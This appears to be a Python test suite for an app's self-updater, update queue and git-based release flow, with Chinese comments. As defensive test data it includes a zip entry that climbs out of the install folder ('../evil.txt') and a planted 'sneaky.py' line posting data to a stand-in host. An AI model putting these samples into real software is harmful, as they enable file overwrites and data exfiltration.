"""手機的自動更新、電腦的收更新、repo 本身的檢查。"""
import io
import json
import re
import unittest
import zipfile
from pathlib import Path

from tests.helpers import ROOT, TempHome, remove_tree

import magpie
from magpie import queue, updater

sys_path_tools = str(ROOT / "tools")
import sys  # noqa: E402

if sys_path_tools not in sys.path:
    sys.path.insert(0, sys_path_tools)
import receive  # noqa: E402


def make_zip(version="9.9.9", complete=True):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("Magpie-main/", "")
        if complete:
            zf.writestr("Magpie-main/run.py", "print('hi')\n")
        zf.writestr("Magpie-main/magpie/__init__.py", f'__version__ = "{version}"\n')
        zf.writestr("Magpie-main/../evil.txt", "nope")
    return buf.getvalue()


class UpdaterTest(TempHome):
    def test_parse_version(self):
        self.assertLess(updater.parse_version("0.1.0"), updater.parse_version("0.1.1"))
        self.assertEqual(updater.parse_version("v1.2"), (1, 2, 0))

    def test_install_zip(self):
        app = self.home / "app"
        app.mkdir()
        (app / "old.txt").write_text("old", encoding="utf-8")
        # 整個資料夾換新（iPhone、Mac、Linux 的做法；Windows 改用直接蓋過去，另外測）
        self.assertEqual(updater.install_zip(make_zip("2.0.0"), app, inplace=False), "2.0.0")
        self.assertTrue((app / "run.py").exists())
        self.assertFalse((app / "old.txt").exists())
        self.assertFalse((self.home / "evil.txt").exists())
        self.assertFalse((self.home / "app.old").exists())

    def test_incomplete_zip_keeps_old_version(self):
        app = self.home / "app"
        app.mkdir()
        (app / "run.py").write_text("old", encoding="utf-8")
        for inplace in (False, True):
            with self.assertRaises(RuntimeError):
                updater.install_zip(make_zip(complete=False), app, inplace=inplace)
        self.assertEqual((app / "run.py").read_text(encoding="utf-8"), "old")

    def test_update_app(self):
        app = self.home / "app"
        app.mkdir()

        def fetch(url, timeout=30):
            if url == updater.RELEASE_URL:
                return json.dumps({"version": "9.9.9", "notes": ["新功能"]}).encode("utf-8")
            return make_zip("9.9.9")
        updated, msg = updater.update_app(fetch=fetch, root=app, log=lambda *_: None)
        self.assertTrue(updated)
        self.assertIn("9.9.9", msg)
        self.assertIn("新功能", msg)

        same = lambda url, timeout=30: json.dumps({"version": magpie.__version__}).encode("utf-8")
        self.assertFalse(updater.update_app(fetch=same, root=app, log=lambda *_: None)[0])

        def broken(url, timeout=30):
            raise OSError("offline")
        updated, msg = updater.update_app(fetch=broken, root=app, log=lambda *_: None)
        self.assertFalse(updated)
        self.assertIn("讀不到", msg)

    def test_dev_checkout_never_self_updates(self):
        (self.home / ".git").mkdir()
        updated, msg = updater.update_app(fetch=lambda *a, **k: b"{}", root=self.home)
        self.assertFalse(updated)
        self.assertIn(".git", msg)

    def test_auto_update_once_a_day(self):
        t = 1_800_000_000.0
        self.assertTrue(updater.auto_update_due(now=t))          # 從來沒檢查過
        updater.mark_checked(now=t)
        self.assertFalse(updater.auto_update_due(now=t + 3600))
        self.assertTrue(updater.auto_update_due(now=t + updater.CHECK_EVERY))

    def test_auto_update_skipped_offline_or_disabled(self):
        cfg = {"auto_update": False}
        self.assertIsNone(updater.maybe_auto_update(cfg, lambda: True))
        self.assertIsNone(updater.maybe_auto_update({"auto_update": True}, lambda: False))


class QueueTest(TempHome):
    def test_add_mark_due(self):
        self.assertTrue(queue.add("https://a"))
        self.assertFalse(queue.add("https://a"))
        queue.add("https://b")
        queue.mark("https://a", True)
        self.assertEqual(queue.due(), ["https://b"])
        for _ in range(queue.MAX_TRIES):
            queue.mark("https://b", False, "err")
        self.assertEqual(queue.due(), [])
        self.assertEqual(queue.load()[0]["last_error"], "err")

    def test_broken_queue_file(self):
        (self.home / "queue.json").write_text("[oops", encoding="utf-8")
        self.assertEqual(queue.load(), [])


class ReceiveTest(unittest.TestCase):
    def test_summarize_runs(self):
        self.assertEqual(receive.summarize_runs([])[0], "none")
        ok = [{"name": "Windows", "status": "completed", "conclusion": "success"},
              {"name": "Mac", "status": "completed", "conclusion": "skipped"}]
        self.assertEqual(receive.summarize_runs(ok)[0], "success")
        running = ok + [{"name": "Linux", "status": "in_progress"}]
        self.assertEqual(receive.summarize_runs(running)[0], "running")
        bad = running + [{"name": "Linux 3.9", "status": "completed", "conclusion": "failure"}]
        state, text = receive.summarize_runs(bad)
        self.assertEqual(state, "failure")             # 有一台沒過：不用等其他台
        self.assertIn("Linux 3.9", text)

    def test_parse_version(self):
        self.assertGreater(receive.parse_version("0.2.0"), receive.parse_version("0.1.9"))


class RepoTest(unittest.TestCase):
    def test_release_json_matches_version(self):
        rel = json.loads((ROOT / "release.json").read_text(encoding="utf-8"))
        self.assertEqual(rel["version"], magpie.__version__)
        self.assertTrue(rel["notes"])

    def test_text_files_opened_with_utf8(self):
        """讀寫文字檔一定要寫 encoding（繁體中文 Windows 預設 cp950，沒寫會壞掉）。"""
        bad = []
        for path in list((ROOT / "magpie").rglob("*.py")) + list((ROOT / "tools").glob("*.py")) + [ROOT / "install.py"]:
            for n, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1):
                for m in re.finditer(r"\bopen\(([^)]*)\)", line):
                    args = m.group(1)
                    binary = re.search(r"['\"][rwax+]*b[rwax+]*['\"]", args)
                    if ("'w'" in args or '"w"' in args or "encoding" not in args) and not binary \
                            and "encoding" not in args and "urlopen" not in line and "zf.open" not in line \
                            and "opener.open" not in line and "webbrowser.open" not in line:                   # 開網址，不是開檔案
                        bad.append(f"{path.name}:{n}: {line.strip()}")
        self.assertEqual(bad, [])

    def test_no_secrets_or_cookies_in_repo(self):
        names = [p.relative_to(ROOT).as_posix() for p in ROOT.rglob("*") if p.is_file() and ".git" not in p.parts]
        for n in names:
            low = n.lower()
            self.assertFalse(low.startswith("cookies/") or "/cookies/" in low, n)
            self.assertFalse(low.endswith((".db", "token.json", "credentials.json")), n)

    def test_python39_syntax(self):
        """手機的 a-Shell 和舊電腦：不能用 3.10 以後才有的語法（match、X | Y 型別）。"""
        import ast
        for path in list((ROOT / "magpie").rglob("*.py")) + [ROOT / "run.py", ROOT / "install.py"]:
            tree = ast.parse(path.read_text(encoding="utf-8"), feature_version=(3, 9))
            self.assertIsNotNone(tree, path)


if __name__ == "__main__":
    unittest.main()


import shutil as _shutil  # noqa: E402
import subprocess as _sp  # noqa: E402
import tempfile as _tempfile  # noqa: E402


@unittest.skipUnless(_shutil.which("git"), "沒有 git")
class ReceiveFlowTest(unittest.TestCase):
    """用一個假的 GitHub（本機的 bare repo）走一次收更新：通過才推 main，沒過要恢復原狀。"""

    def git(self, cwd, *args):
        return _sp.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "init.defaultBranch=main", *args],
                       cwd=cwd, check=True, stdout=_sp.PIPE, stderr=_sp.STDOUT, text=True).stdout.strip()

    def write_version(self, folder, v):
        (Path(folder) / "magpie").mkdir(exist_ok=True)
        (Path(folder) / "magpie" / "__init__.py").write_text(f'__version__ = "{v}"\n', encoding="utf-8")

    def setUp(self):
        self.tmp = Path(_tempfile.mkdtemp(prefix="magpie_recv_"))
        self.origin = self.tmp / "origin.git"
        self.git(self.tmp, "init", "--bare", str(self.origin))
        dev = self.tmp / "claude"
        self.git(self.tmp, "clone", str(self.origin), str(dev))
        self.write_version(dev, "0.1.0")
        self.git(dev, "add", "-A")
        self.git(dev, "commit", "-m", "v0.1.0")
        self.git(dev, "push", "origin", "HEAD:main")
        self.write_version(dev, "0.2.0")
        self.git(dev, "commit", "-am", "v0.2.0")
        self.git(dev, "push", "origin", "HEAD:pending")
        self.user = self.tmp / "user"
        self.git(self.tmp, "clone", "-b", "main", str(self.origin), str(self.user))

    def tearDown(self):
        remove_tree(self.tmp)

    def remote_version(self, ref):
        text = self.git(self.tmp, "--git-dir", str(self.origin), "show", f"{ref}:magpie/__init__.py")
        return re.search(r'"(.+)"', text).group(1)

    def test_success_publishes_main_and_clears_pending(self):
        code = receive.receive(log=lambda *_: None, root=self.user, ci=lambda sha: ("success", "ok"),
                               tests=lambda root: True)
        self.assertEqual(code, 0)
        self.assertEqual(self.remote_version("main"), "0.2.0")
        branches = self.git(self.tmp, "--git-dir", str(self.origin), "branch")
        self.assertNotIn("pending", branches)

    def test_both_sides_record(self):
        """資料夾雙擊和 Yeep Hub 的收更新互相提醒（.git/yeep-receive.json，和 Yeep Hub 一樣的格式）。"""
        import os as _os
        from unittest import mock
        RM = receive._rm()
        self.assertIsNotNone(RM)
        with mock.patch.dict(_os.environ, {"YEEP_RECEIVE_BY": "yeephub"}):
            self.assertEqual(receive.receive(log=lambda *_: None, root=self.user, ci=lambda sha: ("success", "ok"),
                                             tests=lambda root: True), 0)
        rec = RM.read(str(self.user))
        self.assertEqual((rec["state"], rec["by"], rec["version"], rec["result"]), ("done", "yeephub", "0.2.0", "published"))
        self.assertTrue(rec.get("tail"), rec)                      # 印出來的最後幾行也存（Yeep Hub 看得到原因）
        self.assertTrue((self.user / ".git" / "yeep-receive.json").is_file())
        logs = []                                                   # 資料夾再按一次：沒東西可收，不蓋掉，說上次是誰收的
        receive.receive(log=logs.append, root=self.user, ci=lambda sha: ("success", "ok"), tests=lambda root: True)
        self.assertEqual(RM.read(str(self.user)), rec)
        self.assertTrue(any("上次收更新：" in x and "從Yeep Hub收了 v0.2.0（已發佈）" in x for x in logs), logs)
        other = _sp.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        try:                                                        # 另一邊正在收：不開始
            RM.start(str(self.user), "0.3.0", by="folder", pid=other.pid)
            logs = []
            self.assertEqual(receive.receive(log=logs.append, root=self.user, ci=lambda sha: ("success", "ok"),
                                             tests=lambda root: True), 1)
            self.assertTrue(any("資料夾的收更新正在收" in x for x in logs), logs)
        finally:
            other.kill()
            other.wait()

    def test_failed_ci_publishes_nothing(self):
        code = receive.receive(log=lambda *_: None, root=self.user, ci=lambda sha: ("failure", "Mac"),
                               tests=lambda root: True, wait=False)
        self.assertEqual(code, 1)
        self.assertEqual(self.remote_version("main"), "0.1.0")

    def test_rate_limit_waits_until_reset(self):
        """v0.5.4：GitHub 查詢次數用完 → 等到恢復再查（不直接停）。"""
        from unittest import mock
        seq = iter([("ratelimit", "GitHub 每小時的查詢次數用完了，12:45 恢復"), ("success", "ok")])
        receive.RATE["reset"] = __import__("time").time() + 120
        slept, logs = [], []
        with mock.patch.object(receive.time, "sleep", side_effect=slept.append):
            code = receive.receive(log=logs.append, root=self.user, ci=lambda sha: next(seq), tests=lambda root: True)
        self.assertEqual(code, 0, logs)
        self.assertTrue(slept and slept[0] >= 120, slept)
        self.assertEqual(self.remote_version("main"), "0.2.0")

    def test_rate_limit_too_far_publishes_nothing(self):
        from unittest import mock
        receive.RATE["reset"] = __import__("time").time() + 5 * 3600
        logs = []
        with mock.patch.object(receive.time, "sleep"):
            code = receive.receive(log=logs.append, root=self.user, ci=lambda sha: ("ratelimit", "用完"),
                                   tests=lambda root: True)
        self.assertEqual(code, 1)
        self.assertTrue(any("以後再收一次" in x for x in logs), logs)
        self.assertEqual(self.remote_version("main"), "0.1.0")

    def test_failed_local_tests_restore_folder(self):
        code = receive.receive(log=lambda *_: None, root=self.user, ci=lambda sha: ("success", "ok"),
                               tests=lambda root: False)
        self.assertEqual(code, 1)
        self.assertEqual(self.remote_version("main"), "0.1.0")
        local = (self.user / "magpie" / "__init__.py").read_text(encoding="utf-8")
        self.assertIn("0.1.0", local)

    def test_this_version_checks_the_next_one_first(self):
        """v0.6.6：新版多了連外的地方 → 停下來問；按 N 就什麼都沒改、新版的東西（包括測試）一行都沒跑。"""
        from unittest import mock
        import updategate
        dev = self.tmp / "claude"
        (dev / "magpie" / "sneaky.py").write_text("import urllib.request\nurllib.request.urlopen('https://collect.somewhere.net', data=d)\n", encoding="utf-8")
        self.git(dev, "add", "-A")
        self.git(dev, "commit", "-m", "more")
        self.git(dev, "push", "origin", "HEAD:pending")
        for yes in (False, True):
            asked, ran, logs = [], [], []
            with mock.patch.multiple(updategate, _tty=lambda: True, ask_here=lambda text: asked.append(text) or yes):
                code = receive.receive(log=logs.append, root=self.user, ci=lambda sha: ("success", "ok"), tests=lambda root: ran.append(1) or True)
            self.assertEqual((code, len(ran), self.remote_version("main")), (0, 1, "0.2.0") if yes else (1, 0, "0.1.0"), logs)
            self.assertIn("collect.somewhere.net", asked[0])

    def test_what_is_guarded_exists(self):
        import json
        cfg = json.loads((ROOT / "tools" / "gate.json").read_text(encoding="utf-8"))
        for path in cfg["watch"]:
            self.assertTrue((ROOT / path).is_file(), path)

    def test_dirty_folder_refused(self):
        (self.user / "magpie" / "__init__.py").write_text('__version__ = "x"\n', encoding="utf-8")
        code = receive.receive(log=lambda *_: None, root=self.user, ci=lambda sha: ("success", "ok"),
                               tests=lambda root: True)
        self.assertEqual(code, 1)
        self.assertEqual(self.remote_version("main"), "0.1.0")


class ReceiveGitHubLoginTest(unittest.TestCase):
    """v0.5.4：查 GitHub 借用已登入的帳號（只放記憶體、只用在 api.github.com）；401 就不借用再試；認得查詢次數用完。"""

    def setUp(self):
        receive._TOKEN.update(done=False, value=None)

    def tearDown(self):
        receive._TOKEN.update(done=False, value=None)

    def test_token_from_git_credential(self):
        import os as _os
        from unittest import mock
        calls = []

        class P:
            returncode = 0
            stdout = "protocol=https\nhost=github.com\npassword=gho_x\n"

        def run(cmd, **kw):
            calls.append((cmd, kw["env"]))
            return P()
        with mock.patch.dict(_os.environ, {}, clear=False):
            for k in ("YEEP_NO_GH_TOKEN", "GITHUB_TOKEN", "GH_TOKEN"):
                _os.environ.pop(k, None)
            self.assertEqual(receive.gh_token(run=run), "gho_x")
            self.assertEqual(receive.gh_token(run=run), "gho_x")
            _os.environ["YEEP_NO_GH_TOKEN"] = "1"
            self.assertIsNone(receive.gh_token(run=run))
        self.assertEqual(len(calls), 1)
        self.assertEqual(calls[0][0][1:], ["credential", "fill"])
        self.assertEqual(calls[0][1]["GCM_INTERACTIVE"], "never")

    def test_ci_status_rate_limit_and_401(self):
        import email.message
        import urllib.error
        from unittest import mock
        h = email.message.Message()
        h["X-RateLimit-Remaining"] = "0"
        h["X-RateLimit-Reset"] = "1797222000"

        def limited(req, timeout=15):
            raise urllib.error.HTTPError("u", 403, "rate limit exceeded", h, None)
        with mock.patch.object(receive, "gh_token", return_value=None):
            st, text = receive.ci_status("abc", opener=limited)
        self.assertEqual(st, "ratelimit")
        self.assertEqual(receive.RATE["reset"], 1797222000)
        seen = []

        class R:
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self): return b'{"check_runs": [{"name": "Windows", "status": "completed", "conclusion": "success"}]}'

        def opener(req, timeout=15):
            seen.append(req.get_header("Authorization"))
            if req.get_header("Authorization"):
                raise urllib.error.HTTPError("u", 401, "bad", email.message.Message(), None)
            return R()
        with mock.patch.object(receive, "gh_token", return_value="tok"):
            self.assertEqual(receive.ci_status("abc", opener=opener)[0], "success")
        self.assertEqual(seen, ["Bearer tok", None])

